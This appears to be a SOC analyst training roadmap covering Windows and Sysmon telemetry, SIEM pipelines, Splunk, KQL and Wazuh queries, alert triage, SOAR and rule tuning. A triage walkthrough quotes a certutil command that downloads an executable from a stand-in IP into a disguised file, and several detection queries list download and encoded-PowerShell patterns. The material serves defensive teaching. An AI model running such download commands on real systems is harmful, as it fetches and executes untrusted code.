# SOC Operations & SIEM

Security Operations Centers (SOCs) turn noisy raw logs into fast, accurate threat detection and containment. This playbook walks you through Tier 1–3 analyst workflows, log ingestion pipelines, Splunk/Elastic/Wazuh querying, structured alert triage, SOAR playbooks, and rule tuning that actually kills alert fatigue.

---

## The big picture

Think of a **SIEM (Security Information and Event Management)** platform as the security camera DVR and alarm panel for an entire company. Laptops, servers, firewalls, DNS resolvers, and cloud accounts all constantly spit out short status messages ("logs") about who logged in, what program ran, and which server talked to which IP address.

On their own, millions of logs per hour are unreadable. A SIEM collects them in one searchable place, lines up their timestamps in UTC, and runs automated rules ("alerts") when something looks suspicious—like Word launching an encoded PowerShell script, or an account logging in from two continents ten minutes apart.

A **SOC Analyst** is the person watching those alarms. Your job is **not** to blindly click "Close" to empty the queue. Your job is to figure out whether an alert is real trouble, gather the surrounding timeline so you know the full blast radius, stop the bleeding safely, and feed lessons back to the engineers so noisy false alarms stop waking people up at 3 a.m.

![How logs become an incident. Many logs are filtered into alerts, an analyst checks them, and a few become incidents. Lessons go back to improve the rules.](../images/alert-to-incident.svg)

---

## Before you start

Make sure you have the baseline skills below before diving into SIEM queries and triage:

- [Networking & Protocols](../Foundations/Networking-and-Protocols.md) — Understand TCP/UDP ports, DNS resolution, HTTP status codes, and NAT so firewall and proxy logs make sense.
- [Linux & Windows Internals](../Foundations/Linux-and-Windows-Internals.md) — Know Windows Event IDs, parent-child process trees, services, scheduled tasks, and Linux `/var/log` basics.
- [Security Fundamentals & Career](../Foundations/Security-Fundamentals-and-Career.md) — Grasp authentication vs. authorization, least privilege, and the Cyber Kill Chain / MITRE ATT&CK mindset.
- [Programming & Scripting](../Foundations/Programming-and-Scripting.md) — Basic regex and Python/PowerShell reading fluency helps you decode obfuscated attacker commands during triage.

---

## The learning path

Work through these four phases in order: learn what logs tell you, master searching them at scale, and then learn how to run investigations and tune rules without breaking production.

---

### Phase 1: Tier 1–3 SOC Workflows & Telemetry Fundamentals

In plain English, this phase teaches you how a security operations team divides work and which "black box" flight recorders on a computer or network actually contain the answers you need.

#### SOC Tier Structure & Escalation
- **Tier 1 (Alert Triage & Monitoring)**: Watches the live alert queue, checks if an alert is a **True Positive (TP)** (real attack), **Benign True Positive (BTP)** (real rule match, e.g., an authorized pentest or IT script), or **False Positive (FP)** (bad rule logic), enriches IPs/hashes, documents the evidence, and escalates real incidents fast.
- **Tier 2 (Incident Investigation & Containment)**: Picks up escalated alerts, checks neighboring hosts, builds a full timeline from initial click to current state, isolates infected endpoints, disables compromised accounts, and coordinates with IT/IR.
- **Tier 3 (Threat Hunting & Engineering)**: Hunts proactively for quiet attackers who slipped past existing alerts, writes new detection rules, validates them with purple-team tests, and fixes broken log parsers.

#### Essential Telemetry Sources (Know What Each Log Proves)
- **Windows Endpoint Logs**:
  - `Security.evtx`: `4624` (successful logon — check Logon Type `2` local, `3` network/SMB, `10` RDP), `4625` (failed logon), `4688` (process creation — enable command-line auditing), `4697`/`4698` (service/scheduled task created), `4720` (user created), `4768`/`4769` (Kerberos TGT/TGS).
  - `Sysmon`: Event ID `1` (process tree + hashes + parent), `3` (network connection), `7` (DLL loaded), `8` (CreateRemoteThread), `10` (LSASS memory access), `11` (file created), `12/13/14` (registry edits), `22` (DNS query per process).
  - `PowerShell`: Event ID `4104` (Script Block Logging — records the decoded script body even if `-EncodedCommand` was used).
- **Linux Endpoint Logs**: `/var/log/auth.log` or `/var/log/secure` (SSH/sudo), `auditd` (`execve` command execution), `syslog`/`journald`.
- **Network Telemetry**: Firewall allow/deny logs (watch outbound denies too—they catch scanning and blocked C2), DNS query logs, HTTP proxy logs, Zeek (`conn.log`, `dns.log`, `http.log`), VPN/RADIUS logins.
- **Identity & Cloud**: Active Directory Domain Controller logs, Entra ID / Okta sign-in and audit logs, AWS CloudTrail, Microsoft 365 Unified Audit Log.

#### Phase 1 Checklist
- [ ] Explain the difference between TP, BTP, and FP using concrete examples.
- [ ] Memorize the top 10 Windows Security + Sysmon Event IDs (`4624`, `4625`, `4688`, `4698`, `4720`, `Sysmon 1`, `3`, `10`, `11`, `22`) and PowerShell `4104`.
- [ ] Trace a single login from VPN/IdP -> Firewall -> Endpoint `4624` -> Process `Sysmon 1` on paper.
- [ ] Complete [Investigating Windows](https://tryhackme.com/room/investigatingwindows) and note every persistence method found.

> **Done When:** You can look at a raw Windows logon or process-creation event and explain in two sentences who ran what, from which parent process, under which user context, and whether it came from local keyboard, network share, or RDP.

---

### Phase 2: Log Pipelines & SIEM Platforms (Splunk, Elastic, Wazuh)

In plain English, logs do not magically appear in a search bar. They travel through a pipeline: agent -> shipper/buffer -> parser -> database. Knowing the pipeline helps you spot when logs are missing or fields are parsed wrong.

#### Log Ingestion Architecture (4 Stages)
1. **Collection / Agents**: Lightweight forwarders on endpoints and servers (`Splunk Universal Forwarder`, `Elastic Agent / Beats`, `Wazuh Agent`, `FluentBit`, `Syslog-ng / Rsyslog`).
2. **Transport & Buffering**: Message queues (`Kafka`, `Redis`, `Logstash`, `Cribl`) absorb sudden traffic spikes (like a DDoS or worm outbreak) and drop/route noisy debug logs before they burn your SIEM license.
3. **Parsing, Normalization & Enrichment**: Extracting clean fields (`src_ip`, `user`, `process_name`) with regex/grok and mapping every vendor to one common naming scheme—Splunk **CIM** (Common Information Model), Elastic **ECS** (Elastic Common Schema), or **OCSF**—then adding GeoIP, asset owner, and Threat Intel tags.
4. **Storage & Retention Tiers**: **Hot** (fast SSD, last 30–90 days for active queries) -> **Warm** -> **Cold / Frozen** (cheap object storage kept 1+ years for audits and deep IR).

#### SIEM Query Fluency
- **Splunk (SPL)**: Pipe-driven (`search | where | stats | table | sort`). Great for rapid aggregations and ad-hoc pivoting.
- **Elastic / ELK / Elastic Security (KQL & EQL)**: Clean `field : value` syntax (`process.name : "powershell.exe" and process.parent.name : ("winword.exe" or "excel.exe")`) plus EQL sequence matching for multi-step behavior.
- **Wazuh (Open-Source SIEM/XDR)**: Manager + Indexer + Dashboard using OSSEC XML decoders/rules, built-in File Integrity Monitoring (FIM), Security Configuration Assessment (SCA against CIS benchmarks), and optional active response scripts.

#### Phase 2 Checklist
- [ ] Stand up a small local lab (Splunk Free, Elastic, or Wazuh OVA/Docker) and ingest Windows Sysmon + Linux `auth.log`.
- [ ] Write queries that filter by time window, aggregate counts with `stats` / aggregations, and exclude known noise cleanly.
- [ ] Explain why normalized schemas (CIM / ECS / OCSF) matter when writing one rule across Cisco, Palo Alto, and Windows firewalls.
- [ ] Complete [BP: Splunk](https://tryhackme.com/room/bpsplunk) from start to finish without skipping field-extraction exercises.

> **Done When:** Given a fresh dataset of mixed Windows and network logs, you can write a working SPL or KQL query from memory that groups suspicious parent-child process launches by host and user within 5 minutes.

---

### Phase 3: Alert Triage, Playbooks & Use-Case Tuning

In plain English, an alert is just a question ("Hey, did something bad happen here?"), never a verdict. This phase teaches you how to answer that question reliably, build repeatable playbooks, and tune rules so your team trusts every alert.

#### Repeatable 4-Step Alert Triage Checklist
1. **Who / What / Where / When**: Identify exact hostname, IP, user account (standard user vs. local admin vs. Domain Admin vs. service account), asset criticality, and full process chain (`Grandparent -> Parent -> Child`).
2. **Validate Legitimacy**: Is the binary signed by a trusted vendor? Is it sitting in its real folder (`C:\Windows\System32\`) or masquerading in `C:\Users\Public\`? Was there an approved change-management ticket or IT deployment?
3. **Pivot & Scope (The +/- 24-Hour Window)**: Never look at one event in isolation. Check what happened 15 minutes before (email/browser download? RDP login?) and what happened right after (new files, DNS lookups, outbound connections, other hosts touched by the same user or source IP).
4. **Enrich, Decide & Act**: Check unknown hashes/IPs/domains in VirusTotal, MISP, or AbuseIPDB. Record `TP` / `BTP` / `FP` with evidence, then trigger containment if active malice is confirmed.

#### Playbooks & SOAR Automation
- Keep concise, step-by-step runbooks for your highest-frequency alert types:
  - Phishing link click / malicious attachment
  - Impossible travel / credential stuffing / MFA fatigue (push bombing)
  - Brute force followed by a successful login (`4625` burst -> `4624`)
  - Suspicious PowerShell / LOLBins (`certutil`, `mshta`, `rundll32`, `regsvr32`)
  - Canary file / mass file rename (ransomware early warning)
- **Automate Safely**: Auto-run *read-only enrichment* (WHOIS, GeoIP, VirusTotal hash check, AD user department lookup, recent ticket check) on every alert. Put human approval gates in front of *destructive containment* (never auto-isolate Domain Controllers, hypervisors, or core payment databases).

#### Use-Case Tuning & SOC Health Metrics
- Track **False Positive Rate (FPR)**, **MTTD** (Mean Time to Detect), **MTTR** (Mean Time to Respond), and **alerts per analyst shift**.
- When tuning out noisy benign alerts, suppress **specific combinations** (Signer + Exact Path + Parent Process + Command-Line Hash/Regex) with an expiration review date—never broad wildcards.
- Re-test tuned rules using **Atomic Red Team** to prove the rule still catches the real attack after your exclusion was added.

#### Phase 3 Checklist
- [ ] Write a 1-page triage playbook for "Brute Force Followed by Successful Logon" and "Encoded PowerShell from Office".
- [ ] Practice enriching IOCs in MISP via [BT: MISP](https://tryhackme.com/room/btmisp).
- [ ] Run a full multi-host investigation in [Investigating Windows 2.0](https://tryhackme.com/room/investigatingwindows2) and [REvil Corp](https://tryhackme.com/room/revilcorp).
- [ ] Practice tuning a noisy rule by excluding one specific signed IT tool without breaking detection of `powershell -enc`.

> **Done When:** You can take a raw high-severity alert, complete a full root-cause and scope timeline, write a clear handoff/escalation note, and propose a safe exclusion rule that preserves true-positive coverage.

### Phase 4: SOC Design, Automation, and Leadership

This phase moves you from handling alerts to building a SOC that people can work in for years.

- [ ] Manage detections as **code**: version control, peer review, automated tests, and an owner for every rule
- [ ] Use **AI assistants with care**: let them summarize and enrich, check their claims against raw logs, and keep a person in charge of containment
- [ ] Plan **capacity**: alerts per analyst, shift handover, escalation rules, and data costs by log source

**Portfolio Project:** Publish a mini SOC repo: ten tested detections, three playbooks, one automated enrichment script, a metrics dashboard, and one full written investigation.

> **Done When:** A new analyst can pick up your repo, investigate a test alert with your playbook, and reach the correct verdict without your help.

---

## Practice

### Sample SIEM Queries You Should Know by Heart

**1. Splunk SPL — Office or Browser Spawning Encoded PowerShell**
```spl
index=windows sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
(ParentImage="*\\winword.exe" OR ParentImage="*\\excel.exe" OR ParentImage="*\\outlook.exe" OR ParentImage="*\\chrome.exe")
Image="*\\powershell.exe"
(CommandLine="*-enc*" OR CommandLine="*-e *" OR CommandLine="*FromBase64String*" OR CommandLine="*DownloadString*")
| stats count earliest(_time) as first_seen latest(_time) as last_seen values(CommandLine) as cmds by host, User, ParentImage
| convert ctime(first_seen) ctime(last_seen)
```

**2. Splunk SPL — Brute Force Followed by Success (Same Source IP Within 15 Minutes)**
```spl
index=windows sourcetype="WinEventLog:Security" (EventCode=4625 OR EventCode=4624)
| sort 0 _time
| streamstats time_window=15m count(eval(EventCode=4625)) as failed_last_15m by src_ip, host
| where EventCode=4624 AND failed_last_15m >= 10
| stats min(_time) as first_success max(failed_last_15m) as failed_logins values(Account_Name) as users by src_ip, host
| convert ctime(first_success)
| sort - failed_logins
```

**3. Elastic KQL — Same PowerShell Parent-Child Anomaly**
```kql
event.category : "process" and event.type : "start" and process.name : ("powershell.exe" or "pwsh.exe") and process.parent.name : ("winword.exe" or "excel.exe" or "mshta.exe")
```

**4. Wazuh / OSSEC Custom Rule Concept (Detecting New Local Admin Additions)**
- Monitor Windows Event ID `4732` (`A member was added to a security-enabled local group`) where the target group is `Administrators`, set rule level `12`, and attach enrichment showing the actor account (`SubjectUserName`) and target account (`MemberSid`).

### End-to-End Triage Walkthrough (5-Minute Real-World Drill)
Suppose an alert fires: **"Suspicious `certutil.exe` network download on `WKSTN-042`"**.
1. **Check the raw command line (`Sysmon Event ID 1`)**:
   `certutil.exe -urlcache -split -f http://198.51.100.77/update.exe C:\Users\jdoe\AppData\Local\Temp\svch0st.exe`
2. **Verify parent process**: `ParentImage` is `C:\Windows\System32\cmd.exe`, whose own parent is `winword.exe`. That rules out Windows Update immediately.
3. **Decode & pivot**:
   - Check `Sysmon Event ID 22` (DNS) and `Event ID 3` (network) around that exact timestamp for `198.51.100.77`.
   - Check `Sysmon Event ID 11` (FileCreate) for `svch0st.exe` and search the entire SIEM for that SHA-256 hash and IP across **all** other hosts.
   - Check `jdoe`'s recent M365/email logs to spot the phishing email that delivered the `.docm` file.
4. **Contain & document**: Isolate `WKSTN-042` via EDR (not a Domain Controller!), reset `jdoe`'s sessions/password, block `198.51.100.77` on the firewall/proxy, and escalate with exact UTC timestamps and PIDs.

### Safe Home Lab Exercise
1. Install **Wazuh** (all-in-one OVA or Docker) or **Splunk Free** in a host-only VM network.
2. Deploy **Sysmon** (using SwiftOnSecurity or `olafhartong/sysmon-modular` config) on a Windows 10/11 VM.
3. Run one harmless **Atomic Red Team** test (e.g., `T1059.001` PowerShell `Write-Host` via `-EncodedCommand`) and trace how long it takes from execution to appearing in your SIEM search bar.

### TryHackMe Hands-On Practice
1. **SIEM & Threat Intelligence**
   - [BP: Splunk](https://tryhackme.com/room/bpsplunk) — Splunk SPL searching, field extraction, and attack investigation
   - [BT: MISP](https://tryhackme.com/room/btmisp) — Threat sharing, IOC correlation, and SIEM integration workflows
2. **Host Log Investigation**
   - [Investigating Windows](https://tryhackme.com/room/investigatingwindows) — Event logs, scheduled tasks, accounts, persistence
   - [Investigating Windows 2.0](https://tryhackme.com/room/investigatingwindows2) — Deeper host & log triage
   - [Investigating Windows 3.x](https://tryhackme.com/room/investigatingwindows3) — Advanced attacker artifacts on Windows
3. **SOC Scenario & Incident Practice**
   - [REvil Corp](https://tryhackme.com/room/revilcorp) — Investigating a ransomware-themed attack
   - [Advent of Cyber 2](https://tryhackme.com/room/adventofcyber2) & [Advent of Cyber 3](https://tryhackme.com/room/adventofcyber3) — Guided Blue Team log & triage challenges
   - [Tickets 1](https://tryhackme.com/room/tickets1) & [Tickets 2](https://tryhackme.com/room/tickets2) — Incident ticket-style scenarios

---

## Mistakes to avoid

1. **Blanket-allowlisting `powershell.exe`, `cmd.exe`, or `C:\Temp\`**:
   - *Why it fails*: Attackers live inside those exact binaries and directories. One broad exclusion blinds your entire fleet.
   - *Do this instead*: Exclude only the **exact signed script path + parent process + command-line pattern** (and expire the exception in 90 days).
2. **Auto-isolating Domain Controllers, hypervisors, or core databases**:
   - *Why it fails*: Taking a DC offline via SOAR because of a noisy false positive locks every employee out of Active Directory, email, and VPNs—causing a self-inflicted outage worse than the alert.
   - *Do this instead*: Tag Tier-0 infrastructure as `critical-no-auto-isolate` and require human Tier 2/IR sign-off before network containment.
3. **Alert hoarding without tuning ("We get 4,000 alerts a day, just ignore them")**:
   - *Why it fails*: Real ransomware gets buried on page 42 of an unworked queue while analysts burn out clicking "Close".
   - *Do this instead*: Run weekly "Top 10 Noisiest Rules" reviews; either tune a rule down to actionable precision or demote it to a threat-hunting dashboard until fixed.
4. **Ignoring normal business baselines**:
   - *Why it fails*: If you don't know when your IT team runs Nessus scans, SCCM pushes, or nightly backups, you will escalate normal admin traffic as an attack—or worse, assume a real attack is "probably just IT."
   - *Do this instead*: Maintain a living asset/service inventory and scheduled-scanner calendar inside your SIEM lookup tables.
5. **Investigating only the single alerted timestamp**:
   - *Why it fails*: Seeing a suspicious `whoami` command means nothing if you miss the phishing attachment 4 minutes earlier and the LSASS dump 2 minutes later.
   - *Do this instead*: Always pull at least +/- 30 minutes (and 24 hours for user logins) around the triggering event before closing any alert.
6. **Uploading internal company files or private scripts to public VirusTotal/sandboxes**:
   - *Why it fails*: Anyone with a paid VT Enterprise account can download your proprietary source code, internal IPs, or customer data.
   - *Do this instead*: Search by **SHA-256 hash first**; only detonate unknown binaries inside an isolated, private sandbox.

---

## Free tools

| Category | Tools & References |
| :--- | :--- |
| **Enterprise & Open SIEMs** | [Splunk](https://www.splunk.com), Elastic Security (ELK), [Wazuh](https://wazuh.com), [AlienVault OSSIM / USM](https://www.alienvault.com), [LogRhythm](https://logrhythm.com), [Sumo Logic](https://www.sumologic.com) |
| **Log & Host Monitoring** | [OSSEC](https://www.ossec.net), [ManageEngine Event Log Analyzer](https://www.manageengine.com), [SolarWinds Security Event Manager](https://www.solarwinds.com), [Netwrix Event Log Manager](https://www.netwrix.com) |
| **TIP / Enrichment** | MISP, OpenCTI, VirusTotal (hash lookup), AbuseIPDB |
| **Telemetry Collectors** | Sysmon (with SwiftOnSecurity / Olaf Hartong modular config), Auditbeat, Winlogbeat |
| **Validation & Practice** | Atomic Red Team, EVTX-ATTACK-SAMPLES, [CyberDefenders](https://cyberdefenders.org/), [LetsDefend](https://letsdefend.io/) |

---

## What to learn next

- Escalate deeper into volatile memory, disk timelines, and containment in [Incident Response & DFIR](./Incident-Response-and-DFIR.md).
- Master endpoint visibility and Sysmon tuning in [Endpoint Security, EDR & Sysmon](./Endpoint-Security-EDR-and-Sysmon.md).
- Build portable Sigma and YARA detections from scratch in [Threat Hunting & Detection Engineering](./Threat-Hunting-and-Detection-Engineering.md).
- Cross-reference external domain, IP, and breach intelligence in [OSINT Roadmap](../OSINT%20Roadmap/README.md).
